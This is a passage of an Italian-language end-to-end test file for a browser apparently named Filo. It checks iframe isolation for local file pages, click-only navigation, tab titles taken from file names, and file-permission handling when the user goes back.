  await expect(vista || await paginaDellaScheda(app, aperte[0].id, (p) => p.url().startsWith(sito))).toHaveTitle('Il sito vero', { timeout: 10_000 });
  expect(await schedaFile(app, 'collegamenti.html'), 'la pagina del file resta dov\'era').toBe(id);

  // La pagina da sola, passato il clic, non porta da nessuna parte.
  await new Promise((ok) => setTimeout(ok, 1500));
  await pagina.evaluate((u) => { window.open(u); setTimeout(() => { location.href = u; }, 50); }, altro);
  await new Promise((ok) => setTimeout(ok, 1500));
  expect(await schedeSul(altro), 'senza clic nessuna scheda').toEqual([]);
  expect(await schedaFile(app, 'collegamenti.html'), 'e la scheda resta sul file').toBe(id);
});

// #1905.13 — una cornice con una pagina della stessa cartella si vede, ma la pagina non ne legge il contenuto.
test('una pagina del computer mostra nella cornice la pagina accanto, senza leggerla, e non una fuori dalla cartella', async ({ app }) => {
  const radice = cartellaTemporanea('cornice-');
  const dir = join(radice, 'documentazione');
  mkdirSync(dir, { recursive: true });
  mkdirSync(join(radice, 'altrove'), { recursive: true });
  writeFileSync(join(dir, 'accanto.html'), '<!doctype html><meta charset="utf-8"><title>Accanto</title><p id="x">CONTENUTO ACCANTO</p>');
  writeFileSync(join(radice, 'altrove', 'fuori.html'), '<!doctype html><title>Fuori</title><p>FUORI</p>');
  const file = join(dir, 'cornici.html');
  writeFileSync(file, `<!doctype html><meta charset="utf-8"><title>Con cornici</title>
    <iframe id="f" src="accanto.html" width="400" height="120"></iframe>
    <iframe id="g" src="${pathToFileURL(join(radice, 'altrove', 'fuori.html')).href}" width="400" height="120"></iframe>`);
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `apri ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'cornici.html')), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, id);
  const pagina = await paginaFile(app, id, 'cornici.html');
  await expect(pagina).toHaveTitle('Con cornici', { timeout: 10_000 });
  const testi = () => tm(app, async (t, i) => {
    const wc = t.tabs.find((x) => x.id === i).view.webContents;
    const out = [];
    for (const f of wc.mainFrame.frames) { try { out.push(await f.executeJavaScript('document.body ? document.body.innerText : ""')); } catch (_) { out.push(''); } }
    return out.join(' | ');
  }, id);
  await expect.poll(testi, { timeout: 10_000, message: 'la cornice mostra la pagina accanto' }).toContain('CONTENUTO ACCANTO');
  expect(await testi(), 'la pagina fuori dalla cartella resta chiusa').not.toContain('FUORI');
  expect(await pagina.evaluate(() => { try { return document.getElementById('f').contentDocument ? document.getElementById('f').contentDocument.body.innerText : null; } catch (_) { return null; } }),
    'la pagina non legge la cornice').toBeNull();
  mkdirSync(SHOTS, { recursive: true });
  await pagina.screenshot({ path: join(SHOTS, 'file-del-computer-cornici.png') });
});

// #1905.14 — un file senza titolo suo (un'immagine, un HTML senza <title>) si chiama col suo nome, anche per Filo.
test('una pagina senza titolo ha sulla linguetta il suo nome, non «Nuova scheda»', async ({ app }) => {
  const dir = join(cartellaTemporanea('titoli-'), 'note');
  mkdirSync(dir, { recursive: true });
  for (const n of ['lista della spesa.html', 'senza-titolo.html']) writeFileSync(join(dir, n), '<!doctype html><p>niente titolo</p>');
  await home(app);
  for (const nome of ['lista della spesa.html', 'senza-titolo.html']) {
    const file = join(dir, nome);
    expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `apri ${file}` })).executed).toBe(true);
    let id = null;
    await expect.poll(async () => (id = await schedaFile(app, encodeURI(nome))), { timeout: 10_000 }).toBeTruthy();
    await expect.poll(() => tm(app, (t, i) => t.tabs.find((x) => x.id === i).title, id), { timeout: 10_000, message: nome }).toBe(nome);
    const elenco = await app.evaluate(async () => globalThis.chrome.tabs.query({}));
    expect(elenco.map((t) => t.title), 'l\'elenco delle schede che Filo vede').toContain(nome);
  }
});

// #2886.2 — cancelletto e percentuale nel nome: sulla linguetta, per Filo e nell'archivio il nome com'è, non codificato.
test('un file col cancelletto o la percentuale nel nome ha il suo nome sulla linguetta, per Filo e nell\'archivio', async ({ app }) => {
  test.setTimeout(60_000);
  const dir = join(cartellaTemporanea('segni-'), 'documenti');
  mkdirSync(dir, { recursive: true });
  await home(app);
  const nomi = ['Fattura #12.html', 'sconto 50%.html'];
  const titoliFile = () => tm(app, (t) => t.tabs.filter((x) => /^file:/.test(x.url || '')).map((x) => x.title));
  for (const [i, nome] of nomi.entries()) {
    writeFileSync(join(dir, nome), 'x');
    expect((await execAction(app, { type: 'NAVIGA', url: join(dir, nome) }, { parole: `apri ${join(dir, nome)}` })).executed).toBe(true);
    await expect.poll(() => titoliFile().then((l) => l.length), { timeout: 10_000 }).toBe(i + 1);
  }
  await expect.poll(titoliFile, { timeout: 8000, message: 'sulla linguetta' }).toEqual(nomi);
  const elenco = await app.evaluate(async () => globalThis.chrome.tabs.query({}));
  for (const nome of nomi) expect(elenco.map((t) => t.title), 'l\'elenco delle schede che Filo vede').toContain(nome);
  for (const id of await tm(app, (t) => t.tabs.filter((x) => /^file:/.test(x.url || '')).map((x) => x.id))) await chiudi(app, id);
  await expect.poll(() => app.evaluate(async () => (await globalThis.SN_ARCHIVED_TABS.listMeta())
    .filter((x) => /^file:/.test(String(x.url || ''))).map((x) => x.title).sort()), { timeout: 8000, message: 'nell\'archivio' }).toEqual([...nomi].sort());
});

// #2886.2 — riaperto Filo, le schede dei file non ancora caricate hanno già il nome del file, non «Nuova scheda».
test('riaperto Filo, le schede dei file che aspettano di caricarsi hanno sulla linguetta il nome del file', async ({ app }) => {
  test.setTimeout(60_000);
  const dir = join(cartellaTemporanea('attesa-'), 'appunti');
  mkdirSync(dir, { recursive: true });
  const nomi = ['primo.html', 'secondo #2.html', 'terzo 100%.html'];
  await home(app);
  for (const [i, nome] of nomi.entries()) {
    writeFileSync(join(dir, nome), `testo ${i}`);
    expect((await execAction(app, { type: 'NAVIGA', url: join(dir, nome) }, { parole: `apri ${join(dir, nome)}` })).executed).toBe(true);
    await expect.poll(() => schedeFile(app), { timeout: 10_000 }).toBe(i + 1);
  }
  const stato = await tm(app, (t) => t.sessionState());
  for (const id of await tm(app, (t) => t.tabs.filter((x) => /^file:/.test(x.url || '')).map((x) => x.id))) await chiudi(app, id);
  stato.activeIndex = stato.tabs.findIndex((u) => !/^file:/.test(u));
  const t0 = Date.now();
  await tm(app, async (t, s) => { await globalThis.SN_STORAGE.setRaw(t._sessionKey(), s); await t.restoreSession(); }, stato);
  const subito = await tm(app, (t) => t.tabs.filter((x) => /^file:/.test(x.url || '')).map((x) => ({ titolo: x.title, attesa: !!x._rinviata })));
  console.log(`[misura] schede dei file rimesse in ${Date.now() - t0} ms`);
  expect(subito.filter((x) => x.attesa).length, 'le schede non in vista aspettano').toBeGreaterThan(0);
  expect(subito.map((x) => x.titolo).sort(), 'col nome del file, prima di caricarsi').toEqual([...nomi].sort());
  const elenco = await app.evaluate(async () => globalThis.chrome.tabs.query({}));
  for (const nome of nomi) expect(elenco.map((t) => t.title), 'l\'elenco delle schede che Filo vede').toContain(nome);
});

// #2886.2 — un collegamento a un sito dentro la cornice di una pagina del computer: col clic il sito si apre.
test('in una pagina del computer il clic su un collegamento a un sito dentro una cornice apre il sito in una scheda normale', async ({ app, testServer }) => {
  test.setTimeout(60_000);
  const sito = testServer.html('<!doctype html><title>Il progetto</title><p>sito</p>');
  const altro = testServer.html('<!doctype html><title>Da sola</title><p>no</p>');
  const dir = join(cartellaTemporanea('cornice-web-'), 'documentazione');
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, 'menu.html'), `<!doctype html><meta charset="utf-8"><title>Menu</title>
    <p style="margin:20px"><a id="sito" href="${sito}">sito del progetto</a></p>`);
  const file = join(dir, 'documentazione.html');
  writeFileSync(file, `<!doctype html><meta charset="utf-8"><title>Documentazione</title>
    <iframe id="f" src="menu.html" width="500" height="160" style="border:0"></iframe>`);
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `apri ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'documentazione.html')), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, id);
  const pagina = await paginaFile(app, id, 'documentazione.html');
  await expect(pagina).toHaveTitle('Documentazione', { timeout: 10_000 });
  let cornice = null;
  await expect.poll(() => Boolean(cornice = pagina.frames().find((f) => f.url().endsWith('menu.html'))), { timeout: 10_000 }).toBe(true);
  const box = await cornice.locator('#sito').boundingBox();
  const schedeSul = (u) => tm(app, (t, u) => t.tabs.filter((x) => String(x.url || '') === u).map((x) => ({ id: x.id, file: x.partition })), u);
  await new Promise((ok) => setTimeout(ok, 1500));
  const t0 = Date.now();
  await pagina.mouse.click(box.x + box.width / 2, box.y + box.height / 2);
  let aperte = [];
  await expect.poll(async () => (aperte = await schedeSul(sito)).length, { timeout: 10_000, message: 'il clic nella cornice apre il sito' }).toBe(1);
  console.log(`[misura] collegamento nella cornice aperto in ${Date.now() - t0} ms`);
  expect(aperte[0].id, 'in una scheda nuova').not.toBe(id);
  expect(String(aperte[0].file || ''), 'fuori dalla sessione del file').not.toMatch(/file-del-computer/);
  expect(await schedaFile(app, 'documentazione.html'), 'la pagina del file resta').toBe(id);
  const menuInCornice = async () => {
    const f = pagina.frames().find((x) => x.url().endsWith('menu.html'));
    return f ? f.evaluate(() => Boolean(document.getElementById('sito'))).catch(() => false) : false;
  };
  await expect.poll(menuInCornice, { timeout: 10_000, message: 'la cornice torna sul suo menu, non su una pagina d\'errore' }).toBe(true);
  // La cornice da sola, senza clic, non porta da nessuna parte.
  await new Promise((ok) => setTimeout(ok, 1500));
  cornice = pagina.frames().find((f) => f.url().endsWith('menu.html'));
  await cornice.evaluate((u) => { location.href = u; }, altro).catch(() => {});
  await new Promise((ok) => setTimeout(ok, 1500));
  expect(await schedeSul(altro), 'senza clic nessuna scheda').toEqual([]);
});

// #2886.2 — Indietro verso un file che la scheda non legge più: torna, con la cartella del file, e un permesso solo lì.
test('riaperta una scheda passata dal file al web, Indietro torna al file con le sue immagini, senza permessi in più', async ({ app, testServer }) => {
  test.setTimeout(90_000);
  const { file } = preparaIndice();
  const sito = testServer.html('<!doctype html><title>Sul web</title><p>web</p>');
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `apri ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'indice.html')), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, id);
  await expect(await paginaFile(app, id, 'indice.html')).toHaveTitle('Indice', { timeout: 10_000 });
  await tm(app, (t, a) => t.navigate(a.id, a.sito), { id, sito });
  await expect.poll(() => tm(app, (t, i) => t.tabs.find((x) => x.id === i).url, id), { timeout: 10_000 }).toBe(sito);
  await chiudi(app, id);
  await riapri(app);
  let r = null;
  await expect.poll(async () => (r = await tm(app, (t, u) => (t.tabs.find((x) => x.url === u) || {}).id || null, sito)), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, r);
  expect(await tm(app, (t, i) => t.tabs.find((x) => x.id === i)._fileConcesso || null, r), 'sul web la scheda non legge file').toBeNull();
  await tm(app, (t, i) => t.goBack(i), r);
  await expect.poll(() => schedaFile(app, 'indice.html'), { timeout: 10_000, message: 'Indietro torna al file' }).toBe(r);
  const indice = await paginaFile(app, r, 'indice.html');
  await expect(indice).toHaveTitle('Indice', { timeout: 10_000 });
  // La foto accanto all'indice si vede: la scheda legge di nuovo la sua cartella.
  await expect.poll(() => indice.evaluate(() => new Promise((ok) => { const i = new Image(); i.onload = () => ok(i.naturalWidth); i.onerror = () => ok(0); i.src = 'foto.png'; })),
    { timeout: 10_000, message: 'la cartella del file si legge' }).toBeGreaterThan(0);
  const concessa = await tm(app, (t, i) => t.tabs.find((x) => x.id === i)._fileConcesso, r);
  expect(concessa, 'un permesso per il file di Indietro').toBeTruthy();
  // Un capitolo della stessa cartella e di nuovo Indietro: il permesso c'è già, non se ne dà un altro.
  await indice.locator('#ctrl').click();
  await expect.poll(() => schedaFile(app, 'cap2.html'), { timeout: 10_000 }).toBe(r);
  await tm(app, (t, i) => t.goBack(i), r);
  await expect.poll(() => schedaFile(app, 'indice.html'), { timeout: 10_000 }).toBe(r);
  expect(await tm(app, (t, i) => t.tabs.find((x) => x.id === i)._fileConcesso, r), 'lo stesso permesso').toBe(concessa);
});
